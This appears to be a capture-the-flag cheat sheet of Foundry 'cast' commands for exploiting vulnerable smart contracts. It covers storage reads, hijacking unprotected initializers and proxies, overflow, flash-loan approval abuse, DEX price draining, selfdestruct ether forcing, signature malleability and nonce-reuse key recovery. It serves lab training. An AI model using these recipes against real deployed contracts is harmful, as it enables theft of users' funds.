# Command recipes by class

Variables as in the [methodology sheet](../01-cheatsheets/00-methodology.md): `RPC`, `PK`, `ME`, `SETUP`, `TARGET`.
In fish: `set -x RPC http://…`; the commands below are otherwise identical. To avoid repeating two flags on every line:

```bash
export ETH_RPC_URL=$RPC          # cast and forge read this
alias csend='cast send --private-key $PK'
```

No Foundry? Every `cast calldata` below can be replaced by `python3 ../scripts/evmtool.py calldata '<sig>' <args…>`, and sent
with [solve_web3.py](../scripts/solve_web3.py) (`raw_call`) or plain `curl` ([cast sheet §7](../01-cheatsheets/01-foundry-and-cast.md)).

## 0. Always first

```bash
cast call $SETUP 'TARGET()(address)'              # or the getter the Setup really has
cast call $SETUP 'isSolved()(bool)'
cast balance $ME --ether ; cast balance $TARGET --ether
cast code $TARGET | head -c 200                   # 0x = no contract there (wrong address / destroyed)
for i in $(seq 0 9); do echo "$i $(cast storage $TARGET $i)"; done
```

## 1. Read a "private" value

```bash
cast storage $TARGET 1                                        # plain variable in slot 1
cast storage $TARGET $(cast index address $ME 3)              # mapping(address => …) declared in slot 3
cast storage $TARGET $(cast keccak $(cast to-uint256 2))      # element 0 of a dynamic array declared in slot 2
cast to-ascii 0x…  ;  cast to-dec 0x…  ;  cast parse-bytes32-string 0x…
# constructor arguments = the tail of the deployment transaction's input
cast tx <deploy tx hash> input
# everything a user ever sent or the contract ever logged
cast logs --from-block 0 --address $TARGET
cast block-number ; cast block 1 --full                       # then walk the blocks and read tx inputs
cast 4byte-calldata 0x<calldata>                              # needs internet; offline: evmtool.py selector on guesses
```

Packed variables: several small variables share one slot, **right to left**. `bytes16(x)` of a `bytes32` keeps the **left** half;
`uint128(x)` keeps the **right** half.

## 2. Ownership left open

```bash
csend $TARGET 'Fal1out()' --value 1wei           # typo constructor / unprotected init
csend $TARGET 'initialize(address)' $ME          # initializer nobody called
csend $TARGET 'pwn()'                            # selector forwarded by a delegatecall fallback (Delegation)
csend $TARGET --value 1wei                       # empty calldata -> receive()/fallback() with a side effect
```

## 3. Arithmetic

```bash
csend $TARGET 'transfer(address,uint256)' $OTHER 21                 # 20 tokens, <0.8: balance wraps
csend $TARGET 'setBounds(int64,int64)' -- -2 -1                     # negative arguments need `--` before them
cast max-uint ; cast max-int ; cast min-int                           # useful constants
python3 -c 'print(2**256 // 10**18 + 1)'                            # overflow a `n * 1 ether` price
```

## 4. Randomness that only needs repetition

```bash
while [ "$(cast call $SETUP 'isSolved()(bool)')" != "true" ]; do
  csend $TARGET 'pullTrigger()' >/dev/null
done
```

(fish: `while test (cast call $SETUP 'isSolved()(bool)') != true; csend …; end`)

## 5. Gas-limited call (Recruitment `gasleft() <= 50000`, Blockout undergassing)

```bash
csend $TARGET 'application(uint16,string)' 1337 BOOM --gas-limit 60000
for g in $(seq 1100000 10000 1300000); do csend $TARGET 'registerGateway()' --value 20ether --gas-limit $g; done
```

`cast send` first simulates; a transaction that would revert is not sent. To force it through: add `--gas-limit` (skips the
estimate) or build it with `cast mktx … | cast publish`.

## 6. ERC-20 approval tricks

```bash
csend $TOKEN 'approve(address,uint256)' $ME $(cast max-uint)                       # lock is on transfer() only
csend $TOKEN 'transferFrom(address,address,uint256)' $ME $OTHER $(cast call $TOKEN 'balanceOf(address)(uint256)' $ME)
# pool performs an arbitrary call for you (Truster): make it approve you
DATA=$(cast calldata 'approve(address,uint256)' $ME $(cast max-uint))
csend $POOL 'flashLoan(uint256,address,address,bytes)' 0 $ME $TOKEN $DATA
csend $TOKEN 'transferFrom(address,address,uint256)' $POOL $ME $(cast call $TOKEN 'balanceOf(address)(uint256)' $POOL)
```

## 7. Naive DEX (price = ratio of balances)

```bash
csend $T1 'approve(address,uint256)' $DEX $(cast max-uint); csend $T2 'approve(address,uint256)' $DEX $(cast max-uint)
# swap everything back and forth; before each swap check what you would receive, and cap the last one at the pool's balance
cast call $DEX 'getSwapPrice(address,address,uint256)(uint256)' $T1 $T2 $(cast call $T1 'balanceOf(address)(uint256)' $ME)
csend $DEX 'swap(address,address,uint256)' $T1 $T2 <amount>
```

Uniswap-v2 arithmetic: `out = in * 997 * reserveOut / (reserveIn * 1000 + in * 997)`; reserves from `getReserves()`.

## 8. Proxy / upgrade

```bash
IMPL_SLOT=0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc
ADMIN_SLOT=0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103
IMPL=$(cast parse-bytes32-address $(cast storage $PROXY $IMPL_SLOT)); echo $IMPL
cast storage $IMPL 0                                     # is the implementation itself initialised?
csend $IMPL 'initialize()'                               # if not: you own it
csend $IMPL 'upgradeToAndCall(address,bytes)' $EVIL $(cast calldata 'kill()')
```

## 9. Deploy without a compiler

```bash
csend --create 0x600a600c600039600a6000f3602a60005260206000f3            # 10-byte contract returning 42
csend --create 0x73$(echo $TARGET | cut -c3-)ff --value 1wei              # force 1 wei into $TARGET (PUSH20 addr; SELFDESTRUCT)
cast compute-address $ME --nonce $(cast nonce $ME)                        # where the next deployment will land
cast create2 --deployer $FACTORY --init-code-hash $HASH --ends-with badc0de
```

## 10. Signatures

```bash
cast wallet address --private-key $PK
cast wallet sign --private-key $PK "message"                  # personal_sign (prefixed)
cast wallet sign --private-key $PK --no-hash 0x<32-byte hash> # raw digest
cast tx <hash> --json | jq '{r,s,v,yParity}'                   # signature of an existing transaction
python3 ../scripts/evmtool.py malleate <r> <s> <v>            # second valid signature
python3 ../scripts/evmtool.py nonce-reuse <r> <s1> <z1> <s2> <z2>
```

## 11. You control the node (local anvil / hardhat only — remote CTF nodes normally refuse these)

```bash
cast rpc anvil_setBalance $ME 0x56BC75E2D63100000             # 100 ETH
cast rpc anvil_setStorageAt $TARGET 0x0 $(cast to-uint256 1)
cast rpc anvil_impersonateAccount $OWNER && cast send $TARGET 'withdraw()' --from $OWNER --unlocked
cast rpc evm_increaseTime 86400 && cast rpc evm_mine          # jump a day
cast rpc anvil_mine 300                                       # 300 blocks (blockhash older than 256 -> 0)
```

Always try `cast rpc anvil_setBalance …` once on a remote instance: a few challenges forget to filter the dev methods.

## 12. Finish

```bash
cast call $SETUP 'isSolved()(bool)'
nc $HOST $PORT        # menu option 3 "Get flag"   (or: python3 ../scripts/htb_chain.py $HOST $PORT flag)
```
